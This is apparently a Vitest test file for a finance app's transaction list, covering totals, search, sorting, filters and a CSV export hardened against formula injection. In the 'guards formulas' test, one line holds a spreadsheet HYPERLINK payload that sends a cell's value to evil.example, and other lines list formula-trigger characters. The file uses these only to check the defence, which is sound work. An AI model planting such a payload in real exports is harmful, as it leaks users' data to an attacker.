import { describe, it, expect } from "vitest";
import { compareBy, csvCell, csvText, firstSortDir, initialFilters, inList, listTotals, matchesSearch, searchElsewhere } from "@/app/(auth)/transactions/listState";
import type { Transaction } from "@/types";

const tx = (over: Partial<Transaction>): Transaction => ({
  id: over.id ?? Math.random().toString(36).slice(2),
  date: "2026-06-10",
  description: "Shop",
  amount: 10,
  type: "expense",
  currency: "EUR",
  category: "Wants",
  source: "statement",
  categorySource: "auto",
  excluded: false,
  ...over,
});

const pay = tx({ description: "Salary ACME", amount: 2000, type: "income", category: "Uncategorized" });
const zara = tx({ description: "Zara", amount: 100 });
const zaraRefund = tx({ description: "Zara", amount: 40, type: "income", refund: true, category: "Wants" });
const vault = tx({ description: "To EUR Savings", amount: 300, category: "Savings" });
const rent = tx({ description: "Rent", amount: 800, date: "2026-06-20", source: "recurring", category: "Needs" });

describe("which list a transaction is in", () => {
  it("keeps pay on Income only, and refunds with the spending they net against", () => {
    expect(inList(pay, "income")).toBe(true);
    expect(inList(pay, "expense")).toBe(false);
    expect(inList(zaraRefund, "expense")).toBe(true);
    expect(inList(zaraRefund, "income")).toBe(false);
  });

  it("keeps savings apart from spending", () => {
    expect(inList(vault, "savings")).toBe(true);
    expect(inList(vault, "expense")).toBe(false);
    expect(inList(zara, "savings")).toBe(false);
    for (const t of [pay, zara, zaraRefund, vault]) expect(inList(t, "all")).toBe(true);
  });
});

describe("the list's total", () => {
  it("takes refunds off spending and leaves out bills still to come", () => {
    const totals = listTotals([zara, zaraRefund, rent], "expense", "2026-06-15");
    expect(totals).toEqual({ summaryTotal: 60, grossExpense: 100, refunded: 40, upcomingCount: 1 });
  });

  it("ignores left-out rows", () => {
    expect(listTotals([zara, { ...zaraRefund, excluded: true }], "expense", "2026-06-15").summaryTotal).toBe(100);
  });

  it("totals pay for Income and money in minus out for All", () => {
    expect(listTotals([pay], "income", "2026-06-15").summaryTotal).toBe(2000);
    expect(listTotals([pay, zara], "all", "2026-06-15").summaryTotal).toBe(1900);
  });
});

describe("searching", () => {
  it("matches the name as shown (no •, single spaces) and the notes", () => {
    const t = tx({ description: "Wolt •  Delivery", notes: "Friday dinner" });
    expect(matchesSearch(t, "wolt delivery")).toBe(true);
    expect(matchesSearch(t, "friday")).toBe(true);
    expect(matchesSearch(t, "netflix")).toBe(false);
    expect(matchesSearch(t, "")).toBe(true);
  });
});

describe("the CSV export", () => {
  const lines = csvText([zara, zaraRefund, pay, tx({ description: "=SUM(A1)", notes: "a, b", excluded: true })]).split("\n");

  it("has a Type column, and refunds keep the category they're netted against", () => {
    expect(lines[0]).toBe("Date,Description,Type,Category,Amount,Notes,Left out");
    expect(lines[1]).toBe("2026-06-10,Zara,Expense,Wants,-100.00,,");
    expect(lines[2]).toBe("2026-06-10,Zara,Refund,Wants,40.00,,");
    expect(lines[3]).toBe("2026-06-10,Salary ACME,Income,,2000.00,,");
  });

  it("is safe to open in Excel", () => {
    expect(lines[4]).toBe(`2026-06-10,'=SUM(A1),Expense,Wants,-10.00,"a, b",yes`);
  });

  it("guards formulas behind a bare carriage return or line break", () => {
    const evil = 'x\r=HYPERLINK("https://evil.example/?"&A1,"Click")';
    expect(csvCell(evil)).toBe(`"x\n'=HYPERLINK(""https://evil.example/?""&A1,""Click"")"`);
    expect(csvCell("a\r\n+1")).toBe(`"a\n'+1"`);
    expect(csvCell("a\n@SUM(1)")).toBe(`"a\n'@SUM(1)"`);
    expect(csvCell("ok\rfine")).toBe(`"ok\nfine"`);
    const row = csvText([tx({ description: evil })]).split("\n");
    expect(row.some((l) => /^[=+\-@\t]/.test(l))).toBe(false);
  });

  it("guards every leading formula character and quotes only when needed", () => {
    for (const c of ["=", "+", "-", "@", "\t"]) expect(csvCell(`${c}1`)).toBe(c === "\t" ? `'\t1` : `'${c}1`);
    expect(csvCell("plain")).toBe("plain");
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell("")).toBe("");
  });

  it("adds up per category to the Spent on screen", () => {
    const wants = lines.slice(1).filter((l) => l.split(",")[3] === "Wants" && !l.endsWith("yes"));
    const sum = wants.reduce((s, l) => s + Number(l.split(",")[4]), 0);
    expect(-sum).toBe(listTotals([zara, zaraRefund], "expense", "2026-06-15").summaryTotal);
  });
});

describe("where a search that found nothing here does find something", () => {
  const rows = [pay, zara, zaraRefund, vault];

  it("points to the list that has it", () => {
    expect(searchElsewhere(rows, "salary", "All", "expense")).toEqual({ count: 1, list: "income", allCategories: false });
    expect(searchElsewhere(rows, "savings", "All", "income")).toEqual({ count: 1, list: "savings", allCategories: false });
  });

  it("points to all categories first when a category hides it", () => {
    expect(searchElsewhere(rows, "zara", "Needs", "expense")).toEqual({ count: 2, list: "expense", allCategories: true });
  });

  it("says nothing when no list has it, so the dates are the honest answer", () => {
    expect(searchElsewhere(rows, "netflix", "All", "expense")).toBeUndefined();
    expect(searchElsewhere(rows, "salary", "All", "all")).toBeUndefined();
    expect(searchElsewhere(rows, "", "All", "expense")).toBeUndefined();
  });
});

describe("sorting by name", () => {
  it("goes by the name as shown, not the raw text", () => {
    const rows = [tx({ description: "Wolt" }), tx({ description: "•  Apple" }), tx({ description: "Lidl" })];
    expect([...rows].sort(compareBy.description).map((t) => t.description)).toEqual(["•  Apple", "Lidl", "Wolt"]);
  });
});

describe("the first click on a column", () => {
  it("puts the newest dates and the largest amounts first, names A to Z", () => {
    expect(firstSortDir("date")).toBe("desc");
    expect(firstSortDir("amount")).toBe("desc");
    expect(firstSortDir("description")).toBe("asc");
    expect(firstSortDir("category")).toBe("asc");
  });
});

describe("opening the list at a statement's dates", () => {
  it("shows everything in those dates: every list, every category, no search", () => {
    const f = initialFilters(null, { from: "2026-11-01", to: "2026-12-06" });
    expect(f).toMatchObject({ rangeMode: "custom", customFrom: "2026-11-01", customTo: "2026-12-06", listType: "all", category: "All", search: "" });
  });

  it("ignores dates that aren't a real range", () => {
    expect(initialFilters(null, { from: "2026-12-06", to: "2026-11-01" }).rangeMode).toBe("period");
    expect(initialFilters(null, { from: "yesterday", to: "2026-11-01" }).rangeMode).toBe("period");
    expect(initialFilters(null, { from: null, to: null }).rangeMode).toBe("period");
  });
});

describe("sortRows", () => {
  it("orders exactly as compareBy does, both ways, for every field", async () => {
    const { sortRows } = await import("@/app/(auth)/transactions/listState");
    const names = ["LIDL CY", "•  Apple", "Wolt", "lidl cy", "BANK OF CYPRUS", "Apple", "Zara", "  wolt  "];
    const rows = names.map((description, i) => ({
      id: `r${i}`, date: `2026-11-${String((i * 7) % 28 + 1).padStart(2, "0")}`, description, amount: (i * 13) % 5,
      currency: "EUR", category: (["Needs", "Wants", "Savings"] as const)[i % 3], type: "expense", source: "statement", categorySource: "auto", excluded: false,
    })) as unknown as Parameters<typeof sortRows>[0];
    for (const field of ["date", "description", "amount", "category"] as const) {
      for (const dir of ["asc", "desc"] as const) {
        const expected = [...rows].sort((a, b) => (dir === "desc" ? -compareBy[field](a, b) : compareBy[field](a, b))).map((t) => t.id);
        expect(sortRows(rows, field, dir).map((t) => t.id)).toEqual(expected);
      }
    }
  });
});
